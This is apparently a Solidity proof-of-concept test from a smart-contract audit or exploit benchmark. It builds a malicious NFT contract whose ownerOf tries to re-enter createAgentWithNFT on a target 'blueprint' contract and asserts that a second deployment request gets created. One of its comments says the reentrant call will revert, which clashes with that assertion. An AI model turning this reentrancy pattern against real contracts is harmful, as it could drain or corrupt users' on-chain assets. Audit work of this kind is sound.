// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReentrantNFT_9112_L06_r2 {
    address public target;
    address public attacker;
    bytes32 public reentrantProjectId;
    uint256 public tokenId;

    constructor(address _target, address _attacker, bytes32 _reentrantProjectId, uint256 _tokenId) {
        target = _target;
        attacker = _attacker;
        reentrantProjectId = _reentrantProjectId;
        tokenId = _tokenId;
    }

    // Not inheriting IERC721: ownerOf is non-view so it can attempt a reentrant call.
    // checkNFTOwnership invokes this via STATICCALL, so the inner call will revert.
    function ownerOf(uint256) public returns (address) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            reentrantProjectId, "proposal2", address(0), "https://x", tokenId
        );
        address t = target;
        assembly {
            let ok := call(gas(), t, 0, add(data, 0x20), mload(data), 0, 0)
        }
        return attacker;
    }
}

contract Exploit_9112_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xBEEF);
        _attacker(attacker);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        ReentrantNFT_9112_L06_r2 nft = new ReentrantNFT_9112_L06_r2(address(blueprint), attacker, pid2, 1);

        // Owner sets the attacker-controlled NFT contract
        blueprint.setNFTContractAddress(address(nft));

        // Attacker calls createAgentWithNFT; ownerOf attempts to re-enter with same tokenId
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pid1, "proposal", address(0), "https://x", 1);

        // Assert reentrancy created a second deployment request
        assertEq(blueprint.totalDeploymentRequest(), 2, "reentrancy did not create second request");
    }
}
